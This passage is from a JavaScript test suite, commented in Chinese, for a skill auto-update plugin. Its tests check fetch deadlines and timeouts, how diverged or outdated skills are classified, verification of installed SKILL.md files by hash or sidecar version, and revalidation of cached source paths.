  try { await U.withRowTimeout(Promise.reject(new Error('row-own-error')), 5000, 'x') } catch (e) { ownErr = e }
  ok('rowtimeout(阴性): 行自身的异常不被超时吞掉',
    /row-own-error/.test(String(ownErr?.message || '')), String(ownErr?.message || ''))

  // 静态：worker 真的用了它，而不是定义了却没人调
  const updSrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  // 断言「judge 被 withRowTimeout 包住」这件事本身，不锁死调用写法：
  // 2026-12-12 把调用改成多行（为了先算 rowDeadline）时，原来那条单行正则
  // 立刻 FAIL —— 它盯的是排版而不是行为。改为跨空白匹配，并额外要求
  // 截止时刻真的算出来并传下去，否则「超时」只是不再等、不省网络预算。
  ok('rowtimeout: audit 的 worker 实际套了超时（不是只定义函数）',
    /withRowTimeout\(\s*judge\(entry,\s*ctx,\s*\{[^}]*\}\)/.test(updSrc),
    `call sites=${(updSrc.match(/withRowTimeout\(/g) || []).length}`)
  ok('rowtimeout: 行截止时刻算出来并传给 judge（否则只是「不再等」，网络预算照旧被吃光）',
    /const rowDeadline = Date\.now\(\) \+ ROW_TIMEOUT_MS/.test(updSrc)
      && /judge\(entry,\s*ctx,\s*\{[^}]*deadline:\s*rowDeadline[^}]*\}\)/.test(updSrc),
    updSrc.split('\n').find((l) => /rowDeadline/.test(l)) || 'not found')

  /* ── 行为级：deadline 必须真的让网络层提前收手 ──────────────────────────
   *
   * 静态断言只能证明「变量传下去了」。真正要证的是：预算用尽时**一次 fetch 都不发**。
   * 2026-12-12 真机 3 个 skill 报「单行审计超时（90 秒）」而单独跑 1 秒出结果 ——
   * 差别只在排队，说明「超时」当时只是不再等，被放弃的链仍跑满 93.6 秒的预算。
   * 这里用假 fetch 数调用次数：无 deadline 应跑满 3 轮；已耗尽应 0 次且 reason='deadline'。
   */
  {
    const S = await import('../plugins/dsh-auto-update/lib/skill-source.js')
    const mkFetch = (counter) => async () => {
      counter.n += 1
      await new Promise((r) => setTimeout(r, 10))
      throw new Error('boom')
    }
    const ca = { n: 0 }
    await S.fetchCandidateBodyDetailed({ repo: 'o/r', path: 'SKILL.md' }, { fetchImpl: mkFetch(ca) })
    const cb = { n: 0 }
    const t0 = Date.now()
    const rb = await S.fetchCandidateBodyDetailed(
      { repo: 'o/r', path: 'SKILL.md' },
      { fetchImpl: mkFetch(cb), deadline: Date.now() - 1 },
    )
    const bMs = Date.now() - t0
    ok('rowtimeout(行为): 预算耗尽时一次 fetch 都不发（而不是发完再丢弃）',
      cb.n === 0 && rb.reason === 'deadline', JSON.stringify({ calls: cb.n, reason: rb.reason }))
    ok('rowtimeout(行为): 提前收手是立即的（<50ms，不等任何一轮超时）',
      bMs < 50, `${bMs}ms`)
    ok('rowtimeout(阴性): 不传 deadline 时照旧跑满 3 轮（没有把重试砍掉）',
      ca.n === 3, `calls=${ca.n}`)
  }
}

/* ── find-source 按钮路径必须与审计路径同一口径的预算 ─────────────────────────
 *
 * 2026-12-16 真机事故：面板的「查来源」按钮（`POST /find-source`）走的是
 * `index.js` 里独立的 `resolveSkillSource(...)` 调用，**从来没传过 deadline** ——
 * 而审计主循环那条（`lib/update.js:1729`）是传 `rowDeadline = Date.now() + ROW_TIMEOUT_MS` 的。
 *
 * 后果不是"慢一秒"，是**没有上界**：`pickByContent` 的提前收手判据是
 * `exhausted() = deadline > 0 && ...`，deadline=0 时恒假，
 * 于是每一档、每一个候选都真读完再收工。实测同一份 skill：
 *   · 预算耗尽的 deadline →  3 337 ms
 *   · 不传 deadline        → 282 396 ms   （84.6 倍）
 *   · 真实 90 s 预算       → 82 617 ms，verdict=unknown（未越预算）
 * 用户看到的就是点一下转 4 分半。
 *
 * 这一节钉三件事：① 两个调用点都真的传了 deadline；② 客户端超时必须**长于**
 * 服务端预算（否则浏览器先断开、服务端还在算，结论白丢）；③ 不存在第三个漏网的调用点。
 */
{
  const _r = dirname(dirname(fileURLToPath(import.meta.url)))
  const _idx = readFileSync(join(_r, 'plugins/dsh-auto-update/index.js'), 'utf8')
  const _ui = readFileSync(join(_r, 'plugins/dsh-auto-update/client.js'), 'utf8')
  const _upd = readFileSync(join(_r, 'plugins/dsh-auto-update/lib/update.js'), 'utf8')

  // ① 常量必须来自 update.js 的导出，而不是在 index.js 里另写一个 90000。
  ok('deadline: index.js 从 update.js 导入 ROW_TIMEOUT_MS（不另抄一份数字）',
    /import \{[^}]*\bROW_TIMEOUT_MS\b[^}]*\} from '\.\/lib\/update\.js'/.test(_idx),
    (_idx.split('\n').find((l) => /ROW_TIMEOUT_MS/.test(l) && /^import/.test(l)) || 'not found').trim())

  // ②③ 按**括号结构**取出每个 resolveSkillSource(...) 的实参，而不是靠"往后数 N 个字符"。
  //
  // 为什么不用固定窗口：第一版用的是 800 字符窗口，而这条事故的注释本身就写了
  // 858 字符——判据被自己的文档误报（occurrences=1 却 fail）。窗口既会漏（注释更长时）
  // 又会误伤（真正的 deadline 在窗口外时）。结构匹配才不会因排版变化而漂移。
  const _callArgs = (src, fnName) => {
    const out = []
    const needle = fnName + '('
    let i = src.indexOf(needle)
    while (i >= 0) {
      let j = i + needle.length
      let depth = 1
      // 粗略跳过字符串与模板串，够用了：这些调用点里没有正则字面量
      let quote = null
      for (; j < src.length && depth > 0; j++) {
        const c = src[j]
        if (quote) {
          if (c === '\\') { j++; continue }
          if (c === quote) quote = null
          continue
        }
        if (c === "'" || c === '"' || c === '`') { quote = c; continue }
        if (c === '(') depth++
        else if (c === ')') depth--
      }
      out.push(src.slice(i, j))
      i = src.indexOf(needle, j)
    }
    return out
  }
  const _idxCalls = _callArgs(_idx, 'resolveSkillSource')
  // 传值形态接受两种**等价**写法，但都要求最终连到 `Date.now() + ROW_TIMEOUT_MS`：
  //   ① 直接 `deadline: Date.now() + ROW_TIMEOUT_MS`
  //   ② 先 `const sourceDeadline = Date.now() + ROW_TIMEOUT_MS`，再 `deadline: sourceDeadline`
  // 不接受的：`deadline: 90000`（另抄一份数字，改 update.js 时静默漂移）、
  //           `deadline: 0`、或根本没有 deadline。
  const _budgetVars = new Set(
    [..._idx.matchAll(/const\s+(\w+)\s*=\s*Date\.now\(\)\s*\+\s*ROW_TIMEOUT_MS/g)].map((m) => m[1]),
  )
  const _callHasBudget = (c) => {
    if (/deadline:\s*Date\.now\(\)\s*\+\s*ROW_TIMEOUT_MS/.test(c)) return true
    for (const v of _budgetVars) {
      if (new RegExp('deadline:\\s*' + v + '\\b').test(c)) return true
    }
    return false
  }
  ok('deadline: find-source 按钮路径传了 deadline（与审计同一口径）',
    _idxCalls.some(_callHasBudget),
    `calls=${_idxCalls.length} budgetVars=${[..._budgetVars].join(',') || 'none'}`)
  {
    const bare = _idxCalls.filter((c) => !/\bdeadline\s*:/.test(c))
    ok('deadline: index.js 里每个 resolveSkillSource 调用点都带 deadline（无漏网）',
      _idxCalls.length >= 1 && bare.length === 0,
      `calls=${_idxCalls.length} bare=${bare.length}`)
  }

  // ④ 客户端超时必须**按动作分档**，且每一档都长于该动作在服务端的最坏耗时。
  //
  //    第一版写的是单个 `BRIDGE_TIMEOUT_MS = 120000`，看起来对
  //    find-source（90s 预算）没毛病，却把**全量审计**掐断了 ——
  //    `lib/audit-job.js` 头注释写明一次审计实测 **254 秒**。
  //    修一个超时制造另一个超时，所以这里不只断言"有超时"，
  //    而是逐一校验每个已声明动作的数值是否 > 它自己的服务端下界。
  const _uiTimeouts = {}
  // 键名可带引号也可不带（`'find-source': 120000` 与 `audit: 600000` 都合法）。
  // 第一版只认带引号形态，于是在真实源码上误报 —— 判据绑死排版就是假 FAIL 的来源。
  for (const m of _ui.matchAll(/['"]?(find-source|audit|apply|status|toggle|remove|config|set-config|record-source)['"]?\s*:\s*(\d+)/g)) {
    _uiTimeouts[m[1]] = Number(m[2])
  }
  const _defaultMs = Number((_ui.match(/BRIDGE_TIMEOUT_DEFAULT_MS\s*=\s*(\d+)/) || [])[1])
  const _serverMs = Number((_upd.match(/ROW_TIMEOUT_MS\s*=\s*([\d_]+)/) || [])[1].replace(/_/g, ''))

  ok('deadline: client.js 声明了按动作分档的超时表（不是单个统一值）',
    Object.keys(_uiTimeouts).length >= 2 && Number.isFinite(_defaultMs),
    `actions=${JSON.stringify(_uiTimeouts)} default=${_defaultMs}`)

  ok('deadline: find-source 的客户端超时长于服务端 ROW_TIMEOUT_MS',
    Number.isFinite(_uiTimeouts['find-source']) && Number.isFinite(_serverMs)
      && _uiTimeouts['find-source'] > _serverMs,
    `client=${_uiTimeouts['find-source']} server=${_serverMs}`)

  // 审计实测 254s（lib/audit-job.js 头注释）。硬编码这个下界是有意的：
  // 它是**观测值**，不是可调参数 —— 若哪天审计变快，这条只会更宽松，
  // 不会误报；若有人把超时调到 120s，它立刻红。
  const AUDIT_OBSERVED_MS = 254000
  ok('deadline: audit 的客户端超时长于实测 254s（否则正常审计被自己掐断）',
    Number.isFinite(_uiTimeouts.audit) && _uiTimeouts.audit > AUDIT_OBSERVED_MS,
    `client=${_uiTimeouts.audit} observed=${AUDIT_OBSERVED_MS}`)

  ok('deadline: callBridge 真的按动作取超时（不是只定义表）',
    /signal:\s*AbortSignal\.timeout\(bridgeTimeout\(action\)\)/.test(_ui))

  // ⑤ 行为级：预算耗尽时返回是**立即**的，且不越预算。
  //    这条不碰网络（用假 resolveSkillSource 等价物测不到），改用已在别处验过的
  //    fetchCandidateBodyDetailed 语义：deadline 已过 → 0 次 fetch、reason=deadline。
  //    这里只复核「常量确实被 fetch 层读到」，防止有人把 deadline 改成只写日志。
  ok('deadline: fetchCandidateBodyDetailed 的收手判据仍依赖 deadline > 0',
    /const exhausted = \(\) => deadline > 0 &&/.test(readFileSync(join(_r, 'plugins/dsh-auto-update/lib/skill-source.js'), 'utf8')))
}

/* ── 灰区必须 fall through 到时间判据，不许在那里 return unknown ──────────────
 *
 * 2026-12-12 真机：284 条 skill 里 38 条报「正文有差异……需人工确认」，
 * 而它们的时间锚点（SKILL.md mtime + 上游 commit author date）其实是齐全的。
 * 根因就是正文相似度落在 0.55~0.98 灰区时**提前 return unknown**，
 * 下面的时间判据于是变成不可达代码 —— 加了等于没加。
 *
 * 这一节用注入的正文与上游时间把那条路径真正跑一遍：
 * 上游比本地新 → 必须 outdated；本地比上游新 → 必须 local-only。
 * 只做静态断言的话，「fall through」写成 `if (false)` 也照样绿。
 */
{
  const U = await import('../plugins/dsh-auto-update/lib/update.js')

  // 正文刻意只改几行，让相似度落进灰区（>0.55 且 <0.98）。
  const localBody = [
    '# alpha', '', 'Use this skill when the task matches alpha.', '',
    '## Steps', '1. Read the input.', '2. Produce the output.', '3. Verify.',
  ].join('\n')
  const upBody = localBody.replace('3. Verify.', '3. Verify and report.')

  const mkEntry = (mdMtime) => ({
    name: 'alpha', kind: 'skill', dir: process.cwd(),
    repo: 'acme/skills', md: localBody, mdMtime,
    // 刻意不带 version / slug：走了市场身份分支就摸不到灰区。
    version: null, slug: null, metaFile: null,
  })
  const LATER = Date.UTC(2026, 11, 1)
  const EARLIER = Date.UTC(2026, 9, 1)
  const mkCtx = (upAt) => ({
    deps: {
      fetchCandidateBody: async () => upBody,
      upstreamLatest: async () => ({ latest: 'abc123def456', upstreamAt: upAt, error: null, checkedAt: Date.now() }),
    },
    sourceBudget: null,
  })
  const BASE = { cache: {}, ttlMs: 0, force: true }

  const newerUp = await U.judge(mkEntry(EARLIER), mkCtx(LATER), { ...BASE, probe: { kind: 'skill' } })
  ok('gray: 灰区 + 上游更新 → 必须 outdated（不是「需人工确认」）',
    newerUp.state === 'outdated',
    JSON.stringify({ state: newerUp.state, note: String(newerUp.note || '').slice(0, 90) }))
  ok('gray: 这条结论的依据是时间先后，note 里点出上游与本地两个时刻',
    /比本地新/.test(String(newerUp.note || '')) && /上游 \d{4}-/.test(String(newerUp.note || ''))
      && /本地 SKILL\.md \d{4}-/.test(String(newerUp.note || '')),
    String(newerUp.note || '').slice(0, 160))

  // **本条曾经断言 `local-only` —— 那是在把缺陷固化成判据。**
  //
  // 2026-12-15 全量实测：348 行里 11 行同时带 `source.repo`+`source.path` 和
  // `state='local-only'`。面板把 `local-only` 显示成「本地自有」，于是同一行里
  // 标签说「本机自己写的」、note 说「上游 github.com/xxx/yyy 的正文比本地旧」——
  // 自己打自己。而且 `SELF_MADE_VERDICTS` 含 `unknown`，这类行还会显示
  // 「标为自研」按钮，点一下就把「没有上游」写进 sidecar，抹掉真实的 repo。
  //
  // 正确的结论是 `diverged`：有上游、但两边各走各的。它既不是 outdated
  // （覆盖会丢本地改动），也不是 local-only（上游明明存在）。
  const newerLocal = await U.judge(mkEntry(LATER), mkCtx(EARLIER), { ...BASE, probe: { kind: 'skill' } })
  ok('gray: 灰区 + 本地更新 → diverged（有上游，只是本地领先；不是「本地自有」）',
    newerLocal.state === 'diverged',
    JSON.stringify({ state: newerLocal.state, note: String(newerLocal.note || '').slice(0, 90) }))
  // **核心判据**：这条路径上 repo 是存在的，把它报成 local-only 就是自相矛盾。
  // 用「有 source.repo 却报 local-only」这个组合形式断言，将来谁改回去都会红。
  ok('gray: 判成 diverged 的行不得同时被报成 local-only（有上游就不能叫「本地自有」）',
    !(newerLocal.source?.repo && newerLocal.state === 'local-only'),
    JSON.stringify({ state: newerLocal.state, repo: newerLocal.source?.repo ?? null }))
  // diverged 必须给出 diff 链接与 repo —— 它的全部意义就是「让用户去看差异」。
  ok('gray: diverged 必须交出上游仓库与 diff 链接',
    /github\.com\/acme\/skills\/blob\/HEAD/.test(String(newerLocal.remedy?.caveat || ''))
      && newerLocal.remedy?.repo === 'acme/skills',
    JSON.stringify({ caveat: String(newerLocal.remedy?.caveat || '').slice(0, 110), repo: newerLocal.remedy?.repo ?? null }))
  // 反面：diverged 绝不能带可点的自动升级命令 —— 那会覆盖掉本地改动。
  ok('gray: diverged 的 remedy 必须是 never（不许给自动覆盖）',
    newerLocal.remedy?.auto === 'never' && newerLocal.remedy?.command == null,
    JSON.stringify({ auto: newerLocal.remedy?.auto ?? null, command: newerLocal.remedy?.command ?? null }))
  // 阴性对照：**真的没有上游**时仍必须是 local-only —— 不能为了修这个把两者合并。
  // 走 :1048 那支（`!up`，连 repo 都没有），它不是 diverged。
  // 阴性的正确形式是「不许报 diverged」，**不是**「必须报 local-only」。
  //
  // 没有任何上游坐标的行，结论由定源层决定：查干净了是 local-only，
  // 没查成（集合仓库有失败、限流）是 unknown —— 后者才是诚实结论。
  // 这里要守的不变量只有一条：**没有坐标就说不出「本地领先上游」**。
  const noUp = await U.judge({
    name: 'beta', kind: 'skill', dir: process.cwd(),
    repo: null, md: localBody, mdMtime: LATER, version: null, slug: null, metaFile: null,
  }, { deps: {}, sourceBudget: null }, { ...BASE, probe: { kind: 'skill' } })
  ok('gray(阴性): 没有上游坐标时绝不报 diverged（说不出「本地领先上游」）',
    noUp.state !== 'diverged',
    JSON.stringify({ state: noUp.state, note: String(noUp.note || '').slice(0, 90) }))
  // 而且 note 里也不能出现「比上游…新」这类断言 —— 没有上游就没有先后。
  ok('gray(阴性): 没有上游坐标时 note 不得声称领先于上游',
    !/比上游/.test(String(noUp.note || '')),
    String(noUp.note || '').slice(0, 120))

  // 阴性对照：时间也分不清时必须回到 unknown，且**必须给 diff 链接** ——
  // 用户只知道「说不清」而不知道该看什么，等于没帮助。
  const sameTime = await U.judge(mkEntry(EARLIER), mkCtx(EARLIER), { ...BASE, probe: { kind: 'skill' } })
  ok('gray(阴性): 时间也在容差内 → unknown，不许硬编一个方向',
    sameTime.state === 'unknown', JSON.stringify({ state: sameTime.state }))
  ok('gray(阴性): unknown 时必须交出 diff 链接',
    /github\.com\/acme\/skills\/blob\/HEAD/.test(String(sameTime.remedy?.caveat || '')),
    String(sameTime.remedy?.caveat || '').slice(0, 110))

  // 静态防退回：灰区那一支不许再出现 return out('unknown'
  // （`updSrc` 是上一节的局部变量，这里必须自己读一遍）
  const updSrcGray = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  const grayAt = updSrcGray.indexOf('真正的灰区')
  const grayBlock = grayAt < 0 ? '' : updSrcGray.slice(grayAt, grayAt + 900)
  ok('gray: 灰区不再提前 return unknown（否则时间判据不可达）',
    grayBlock.length > 0 && !/return out\('unknown'/.test(grayBlock),
    grayBlock.split('\n').find((l) => /return out/.test(l)) || `clean (${grayBlock.length}ch)`)

  // ── skill 形态的安装验证：判据是「回读 SKILL.md 与上游同 sha」，不是 commit ──
  //
  // 2026-12-14 真机：面板点「更新 brainstorming」，SKILL.md 确实被覆盖了
  // （note 里给出备份路径），但同行 verification 是
  // `{installed:false, expected:"522986dabe61", actual:null, reason:"not-installed"}`
  // —— 文件改对了，UI 显示失败。根因：verifyInstalled 只有 npm/uv 分支，
  // `skill-raw` 的 upstream 是 `github:owner/repo`，于是掉进 isGithub 分支，
  // 拿 commit 短 sha 去和「纯文件目录里恒为 null 的 gitCommit」比。
  //
  // 这一节必须**行为级**。第一版写了九条静态断言（源码里有没有 `const isSkill =`、
  // 有没有 `readFileSync(md` …），变异体 `false && (...)` 让整支变成死代码，
  // 门禁仍然全绿 —— 字符串还在，分支已经进不去了。静态判据在这里等于装饰。
  // 现在 import 真函数 + 造真文件，判据只能靠行为满足。
  {
    const { createHash } = await import('node:crypto')
    const { verifyInstalled } = _internal
    const { normalizeSkillBody } = await import('../plugins/dsh-auto-update/lib/skill-source.js')
    ok('verify-skill: verifyInstalled 在 _internal 里（门禁能拿到真函数）',
      typeof verifyInstalled === 'function', typeof verifyInstalled)

    const sha = (t) => createHash('sha256').update(normalizeSkillBody(t), 'utf8').digest('hex')
    const skillRow = (extra = {}) => ({
      name: 'probe', kind: 'skill', upstream: 'github:acme/skills',
      remedy: { auto: 'skill-raw' }, latest: 'deadbeef0000', ...extra,
    })

    const vdir = mkdtempSync(join(tmpdir(), 'gau-vskill-'))
    try {
      const body = '---\nname: probe\n---\n\n# Probe\n\nhello\n'
      writeFileSync(join(vdir, 'SKILL.md'), body, 'utf8')
      const wantSha = sha(body)

      // 阳性：正文与 applied.verifiedSha 一致 → installed:true
      const hit = verifyInstalled({ name: 'probe', kind: 'skill' }, 'deadbeef0000',
        skillRow(), { ok: true, via: 'skill-raw', dir: vdir, verifiedSha: wantSha })
      ok('verify-skill(阳性): 回读正文 == 上游 sha → installed:true',
        hit.installed === true, JSON.stringify(hit))

      // 阴性 1：正文对，但**没有 dir**（动作没交出写盘位置）→ 不许谎报成功
      const noDir = verifyInstalled({ name: 'probe', kind: 'skill' }, 'deadbeef0000', skillRow(), null)
      ok('verify-skill(阴性): 没有 applied.dir 时不得谎报 installed',
        noDir.installed === false && noDir.reason === 'dir-unknown', JSON.stringify(noDir))

      // 阴性 2：dir 对但正文被改过，verifiedSha 仍声称是旧值 → 必须判不一致。
      // 这一条才是「回读」的证明：只信 verifiedSha 或只信 applied.ok 都会漏掉它。
      writeFileSync(join(vdir, 'SKILL.md'), body + '\nMUTATED\n', 'utf8')
      const tampered = verifyInstalled({ name: 'probe', kind: 'skill' }, 'deadbeef0000',
        skillRow(), { ok: true, via: 'skill-raw', dir: vdir, verifiedSha: wantSha })
      ok('verify-skill(阴性): 正文被改过（verifiedSha 仍谎称旧值）→ 必须 installed:false',
        tampered.installed === false && tampered.reason === 'content-mismatch', JSON.stringify(tampered))

      // 阴性 3：SKILL.md 根本不存在 → unreadable，不是「内容不一致」
      rmSync(join(vdir, 'SKILL.md'), { force: true })
      const gone = verifyInstalled({ name: 'probe', kind: 'skill' }, 'deadbeef0000',
        skillRow(), { ok: true, via: 'skill-raw', dir: vdir, verifiedSha: wantSha })
      ok('verify-skill(阴性): SKILL.md 不存在 → unreadable（区分于 content-mismatch）',
        gone.installed === false && gone.reason === 'unreadable', JSON.stringify(gone))

      // 判据来源：applied 里没有 verifiedSha 时退回 expected 的短 sha 前缀（仍走正文）
      writeFileSync(join(vdir, 'SKILL.md'), body, 'utf8')
      const fallback = verifyInstalled({ name: 'probe', kind: 'skill' }, wantSha.slice(0, 12),
        skillRow(), { ok: true, via: 'skill-raw', dir: vdir })
      ok('verify-skill: 没有 verifiedSha 时用 expected 短 sha 前缀比（仍走正文）',
        fallback.installed === true, JSON.stringify(fallback))

      // ── skillhub-zip：判据是 sidecar 的 version，不是正文 sha ──────────────
      //
      // 两种形态混用会两头失真：拿 sha 比 skillhub-zip 恒失败（它没有正文 sha），
      // 拿 version 比 skill-raw 也恒失败（它不写 sidecar）。
      // 函数头注释从一开始就写着「skillhub-zip → 纯文件，读 SKILL.md 的
      // sidecar 版本」，这条判据就是在钉住那句话。
      writeFileSync(join(vdir, 'SKILL.md'), body, 'utf8')
      const zipRow = () => ({
        name: 'probe', kind: 'skill', upstream: 'skill:@acme/probe',
        remedy: { auto: 'skillhub-zip' }, latest: '2.1.0',
      })

      // 阴性前置：没有 sidecar → no-sidecar（不是 version-mismatch）
      const noSide = verifyInstalled({ name: 'probe', kind: 'skill' }, '2.1.0', zipRow(), { ok: true, targetDir: vdir })
      ok('verify-zip(阴性): sidecar 缺失 → no-sidecar（区分于版本落后）',
        noSide.installed === false && noSide.reason === 'no-sidecar', JSON.stringify(noSide))

      // 阳性：sidecar 声明 2.1.0，期望 2.1.0
      writeFileSync(join(vdir, '_skillhub_meta.json'), JSON.stringify({ slug: 'probe', version: '2.1.0' }), 'utf8')
      const zipOk = verifyInstalled({ name: 'probe', kind: 'skill' }, '2.1.0', zipRow(), { ok: true, targetDir: vdir })
      ok('verify-zip(阳性): sidecar version == 期望 → installed:true',
        zipOk.installed === true, JSON.stringify(zipOk))

      // 阴性：sidecar 停在旧版本
      writeFileSync(join(vdir, '_skillhub_meta.json'), JSON.stringify({ slug: 'probe', version: '1.9.0' }), 'utf8')
      const zipOld = verifyInstalled({ name: 'probe', kind: 'skill' }, '2.1.0', zipRow(), { ok: true, targetDir: vdir })
      ok('verify-zip(阴性): sidecar 停在 1.9.0 → version-mismatch',
        zipOld.installed === false && zipOld.reason === 'version-mismatch', JSON.stringify(zipOld))

      // 判据隔离：sidecar 形态**不许**去看正文 sha（正文不同也不影响 version 判定）
      writeFileSync(join(vdir, '_skillhub_meta.json'), JSON.stringify({ slug: 'probe', version: '2.1.0' }), 'utf8')
      writeFileSync(join(vdir, 'SKILL.md'), 'completely different body\n', 'utf8')
      const zipIso = verifyInstalled({ name: 'probe', kind: 'skill' }, '2.1.0', zipRow(), { ok: true, targetDir: vdir })
      ok('verify-zip: 判据隔离（正文不同不影响 version 判定）',
        zipIso.installed === true, JSON.stringify(zipIso))
    } finally {
      try { rmSync(vdir, { recursive: true, force: true }) } catch { /* 清不掉不影响判据 */ }
    }
  }
}



// ── 浏览器半区的运行时判据：以子进程方式接进来 ─────────────────────────
//
// `tmp/gate_client_runtime.mjs` 用假的 `window.__ModuleLoader__` 把 client.js
// **真正执行**一遍，验证 apply 不抛、5 个槽逐个注册、HOC 槽把宿主 children
// 交回去、每块非 HOC 槽空 props 渲染不抛。这些都是读源码比不出来的
// （静态断言看不出「apply 一执行就 TypeError」，而宿主对抛错的槽只留一片空白）。
//
// 为什么用子进程而不是 import：那个文件是脚本形态（模块顶层就执行、自带
// `process.exitCode`），而且它需要先把自己伪装成浏览器环境（全局 window /
// document / fetch）再执行 client.js —— 放进本进程会污染后面所有判据的全局。
// 判据取两样：退出码为 0，且它自己的汇总行是 `FAIL 0`。
{
  const { spawnSync } = await import('node:child_process')
  const { join: pjoin, dirname: pdir } = await import('node:path')
  const { fileURLToPath: pfile } = await import('node:url')
  const here = pdir(pfile(import.meta.url))
  const r = spawnSync(process.execPath, [pjoin(here, 'gate_client_runtime.mjs')], {
    encoding: 'utf8', timeout: 120000,
  })
  const out = String(r.stdout || '')
  const tail = out.trim().split('\n').slice(-4).join(' | ')
  ok('client-runtime: 子进程门禁退出码为 0', r.status === 0,
    `status=${r.status} signal=${r.signal} ${tail} ${String(r.stderr || '').slice(0, 400)}`)
  ok('client-runtime: 子进程门禁报告 FAIL 0', /FAIL 0\b/.test(out), tail)
  const m = /PASS (\d+)\s+FAIL (\d+)/.exec(out)
  ok('client-runtime: 子进程门禁确实跑了判据（PASS 数 > 0）',
    Boolean(m) && Number(m[1]) > 0, m ? m[0] : tail)
}

/* ── skill 来源反查：结构闸必须排在内容比对之前 ──────────────────────
 *
 * 缺陷（2026-12-14 真机）：`hindsight-coding-agent` 被定源到
 * `Tejeswini2305/hindsight:hindsight-docs/docs-integrations/skills.md`，
 * 相似度 0.557 刚过门限。那是 **Docusaurus 文档站页面**，讲的是「skill放在哪个
 * 目录」，与 skill 正文天然相似 —— 相似度判据问错了问题。
 *
 * 标定（202 条已定源记录）：我最初写的「候选必须有 `name:` frontmatter」
 * **误杀 6 条真命中**（sim 0.989–0.998，`Claude-Red` 那批是
 * `# SKILL: ...` + `## Metadata` 的旧格式，没有 frontmatter）。
 * 改成「basename 恰好是 SKILL.md」后 **0 误杀**，且抓住 2 个已知负例。
 * 下面两组断言把这个标定结论钉住。 */
{
  const S = await import('../plugins/dsh-auto-update/lib/skill-source.js')
  const { pathLooksLikeSkillMd } = S

  // 阳性对照：候选生成器真正会产出的形态必须全部放行。
  for (const p of [
    'SKILL.md',
    'skills/architecture-analysis/SKILL.md',
    'skills/foo/skill.md',
    'cad/SKILL.md',
    '.claude/skills/x/SKILL.md',
    'plugins/x/skills/SKILL.md',
  ]) {
    ok(`结构闸：放行真 SKILL.md 路径 ${p}`, pathLooksLikeSkillMd(p) === true)
  }

  // 阴性对照：两个实测负例 + 明显不是 skill 的文件。
  for (const [p, why] of [
    ['hindsight-docs/docs-integrations/skills.md', 'Docusaurus 文档页（实测假阳性）'],
    ['skills/working-with-codex/references/imagegen-SKILL.md', '参考文档（实测假阳性）'],
    ['docs/README.md', 'README'],
    ['skills/x/SKILL.md.bak', '备份文件'],
    ['skills/x/SKILL.md.orig', '原始文件'],
  ]) {
    ok(`结构闸：拒绝非 SKILL.md 路径 ${p}`, pathLooksLikeSkillMd(p) === false, why)
  }

  // 「没有证据不能否决」：path 缺失的候选要放行，否则新调用方传 {repo} 会被静默吞掉。
  ok('结构闸：path 缺失时放行（不否决无证据的候选）', pathLooksLikeSkillMd(null) === true)
  ok('结构闸：path 空串时放行', pathLooksLikeSkillMd('') === true)

  // 结构闸必须在**花预算下载之前**生效，否则文档页会挤掉真候选。
  const src = readFileSync(new URL('../plugins/dsh-auto-update/lib/skill-source.js', import.meta.url), 'utf8')
  ok('结构闸：pickByContent 先过滤再 slice（不吃下载预算）',
    /const rejected = \[\][\s\S]{0,700}?const probe = eligible\.slice\(0, limit\)/.test(src))
  ok('结构闸：全被剔光时报 no-skill-md 而不是 unreachable',
    src.includes("verdict: 'no-skill-md'"))
  ok('结构闸：rejected 与 notFound 分开记账',
    /rejected, unreachable, notFound/.test(src) || /rejected,/.test(src))
}

/* 缓存要重新校验，不是免检通道（lib/skill-source.js 的 cachedSourceIsStale）。
 *
 * 事故（2026-12-15 真机）：`imagegen` 与 `hindsight-coding-agent` 在结构闸
 * `pathLooksLikeSkillMd` 上线（`skill-source.js` mtime 23:36）**之前**，于
 * 22:52/22:53 写进了 `upstream-cache.json`。新代码跑完，它们仍然从缓存里
 * 被原样取回：
 *   · imagegen              -> skills/working-with-codex/references/imagegen-SKILL.md
 *   · hindsight-coding-agent -> hindsight-docs/docs-integrations/skills.md
 * 两条 basename 都不是 SKILL.md。结构闸对它们返回 false，但缓存分支把闸门
 * **整个绕过**了 —— 同一套判据在写的时候成立、在读的时候失效。
 *
 * 下面钉三件事：① 判定函数本身对真实坏坐标返回 true；② 对好坐标返回 false
 * （否则会把 210 条好来源全部作废，代价比缺陷本身大）；③ 读路径真的用它。 */
{
  const S = await import('../plugins/dsh-auto-update/lib/skill-source.js')
  const { cachedSourceIsStale, repoFromFrontmatter } = S

  // ①② 真实缓存里的两例必须判定为过期。
  for (const [path, why] of [
    ['skills/working-with-codex/references/imagegen-SKILL.md', '参考文档（实测假阳性）'],
    ['hindsight-docs/docs-integrations/skills.md', 'Docusaurus 文档页（实测假阳性）'],
  ]) {
    ok(`缓存重验：坏坐标判过期 ${path}`, cachedSourceIsStale({ verdict: 'found', path }) === true, why)
  }

  // 阴性对照：好坐标不能被误判成过期。
  for (const path of [
    'skills/foo/SKILL.md',
    'foo/SKILL.md',
    'SKILL.md',
    '.claude/skills/x/SKILL.md',
  ]) {
    ok(`缓存重验：好坐标不判过期 ${path}`, cachedSourceIsStale({ verdict: 'found', path }) === false)
  }

  // 「没有证据不能否决」：path 缺失 / 非 found 结论一律不能用结构闸去否。
  // 否则 `market`、`local`、`unknown` 这些本来就没有 path 的结论会被整批作废。
  ok('缓存重验：path 缺失的 found 不算过期', cachedSourceIsStale({ verdict: 'found', path: null }) === false)
  ok('缓存重验：空 path 不算过期', cachedSourceIsStale({ verdict: 'found', path: '' }) === false)
  ok('缓存重验：非 found 结论（market）不算过期',
    cachedSourceIsStale({ verdict: 'market', path: 'docs/x.md' }) === false)
  ok('缓存重验：null 入参不抛且判否', cachedSourceIsStale(null) === false)
  ok('缓存重验：undefined 入参不抛且判否', cachedSourceIsStale(undefined) === false)

  // ③ 读路径必须在**返回缓存之前**调用它。这是行为能否生效的唯一开关：
  //    判定函数存在但没人调，等于没修。
  //
  //    **光断言「调用了」不够**：把 `!stale &&` 删掉、只留调用，函数照样被调用、
  //    静态正则照样命中，而行为完全没变。所以这里直接盯着条件表达式本身。
  const upd = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  ok('缓存重验：调用结果真的参与判定（不只是调用而不使用）',
    /const stale = cachedSourceIsStale\(hit\)\s*\n\s*if \(!stale && now - hit\.at < ttl\) return \{ \.\.\.hit, fromCache: true \}/.test(upd))
